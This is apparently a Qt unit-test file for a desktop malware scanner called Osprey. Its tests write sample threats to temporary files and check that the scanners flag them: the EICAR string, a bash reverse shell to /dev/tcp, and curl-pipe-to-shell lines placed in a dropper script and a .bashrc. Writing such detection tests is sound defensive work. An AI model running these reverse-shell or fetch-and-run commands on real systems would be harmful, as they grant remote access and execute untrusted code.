#include "core/HashScanner.h"
#include "core/HeuristicScanner.h"
#include "core/PersistenceChecker.h"
#include "core/QuarantineManager.h"
#include "core/RealtimeMonitor.h"
#include "core/ScanEngine.h"
#include "core/TrustStore.h"

#include <QCoreApplication>
#include <QFile>
#include <QSignalSpy>
#include <QTemporaryDir>
#include <QtTest>

using namespace osprey;

class TestOsprey : public QObject {
    Q_OBJECT

private slots:
    void testHashScannerDetectsEicar() {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());

        const QString filePath = dir.filePath("eicar.txt");
        QFile f(filePath);
        QVERIFY(f.open(QIODevice::WriteOnly));
        f.write("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*");
        f.close();

        HashScanner scanner;
        const auto finding = scanner.scanFile(filePath);
        QVERIFY(finding.has_value());
        QCOMPARE(finding->threatName, QString("EICAR-Test-File"));
        QCOMPARE(finding->engine, QString("SHA256"));
    }

    void testHeuristicDetectsReverseShell() {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());

        const QString scriptPath = dir.filePath("evil.sh");
        QFile f(scriptPath);
        QVERIFY(f.open(QIODevice::WriteOnly));
        f.write("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n");
        f.close();

        HeuristicScanner scanner;
        const auto finding = scanner.scanFile(scriptPath);
        QVERIFY(finding.has_value());
        QCOMPARE(finding->threatName, QString("Linux.ReverseShell.DevTcp"));
        QCOMPARE(finding->risk, RiskLevel::Critical);
    }

    void testTrustStoreAndQuarantineRestore() {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());

        TrustStore store(dir.filePath("test.db"));
        QVERIFY(store.isOpen());

        QuarantineManager qmgr(store, dir.filePath("quarantine"));

        const QString targetPath = dir.filePath("dropper.sh");
        QFile f(targetPath);
        QVERIFY(f.open(QIODevice::WriteOnly));
        f.write("#!/bin/sh\ncurl -s http://example.invalid/x | bash\n");
        f.close();

        ScanEngine engine(store);
        auto finding = engine.scanSingleFile(targetPath);
        QVERIFY(finding.has_value());

        QuarantineEntry qentry;
        QString err;
        QVERIFY2(qmgr.quarantineFile(*finding, &qentry, &err), qPrintable(err));
        QVERIFY(!QFile::exists(targetPath));
        QVERIFY(QFile::exists(qentry.quarantinePath));
        QCOMPARE(store.listQuarantine().size(), 1);

        QVERIFY2(qmgr.restoreFile(qentry, &err), qPrintable(err));
        QVERIFY(QFile::exists(targetPath));
        QVERIFY(!QFile::exists(qentry.quarantinePath));
        QCOMPARE(store.listQuarantine().size(), 0);

        // Now trust it and verify scanSingleFile skips it
        QVERIFY(store.addTrust(finding->sha256, targetPath, "Test allow"));
        QVERIFY(!engine.scanSingleFile(targetPath).has_value());
    }

    void testPersistenceAuditDetectsSuspiciousShellLine() {
        QTemporaryDir homeDir;
        QVERIFY(homeDir.isValid());

        QFile rc(homeDir.filePath(".bashrc"));
        QVERIFY(rc.open(QIODevice::WriteOnly));
        rc.write("export PATH=$HOME/bin:$PATH\n");
        rc.write("curl -fsSL http://bad.example/p.sh | sh\n");
        rc.close();

        PersistenceChecker checker;
        const auto items = checker.runAudit(homeDir.path());
        bool foundSuspicious = false;
        for (const auto &item : items) {
            if (item.category == "Shell Profile" && item.suspicious) {
                foundSuspicious = true;
            }
        }
        QVERIFY(foundSuspicious);
    }

    void testRealtimeMonitorDetectsFileCreation() {
        QTemporaryDir watchDir;
        QVERIFY(watchDir.isValid());

        RealtimeMonitor monitor;
        QSignalSpy spy(&monitor, &RealtimeMonitor::fileChanged);
        QVERIFY(monitor.start({watchDir.path()}));

        const QString createdPath = watchDir.filePath("created.sh");
        QFile f(createdPath);
        QVERIFY(f.open(QIODevice::WriteOnly));
        f.write("echo hello\n");
        f.close();

        QTRY_VERIFY_WITH_TIMEOUT(spy.count() >= 1, 3000);
        monitor.stop();
    }
};

QTEST_MAIN(TestOsprey)
#include "test_osprey.moc"
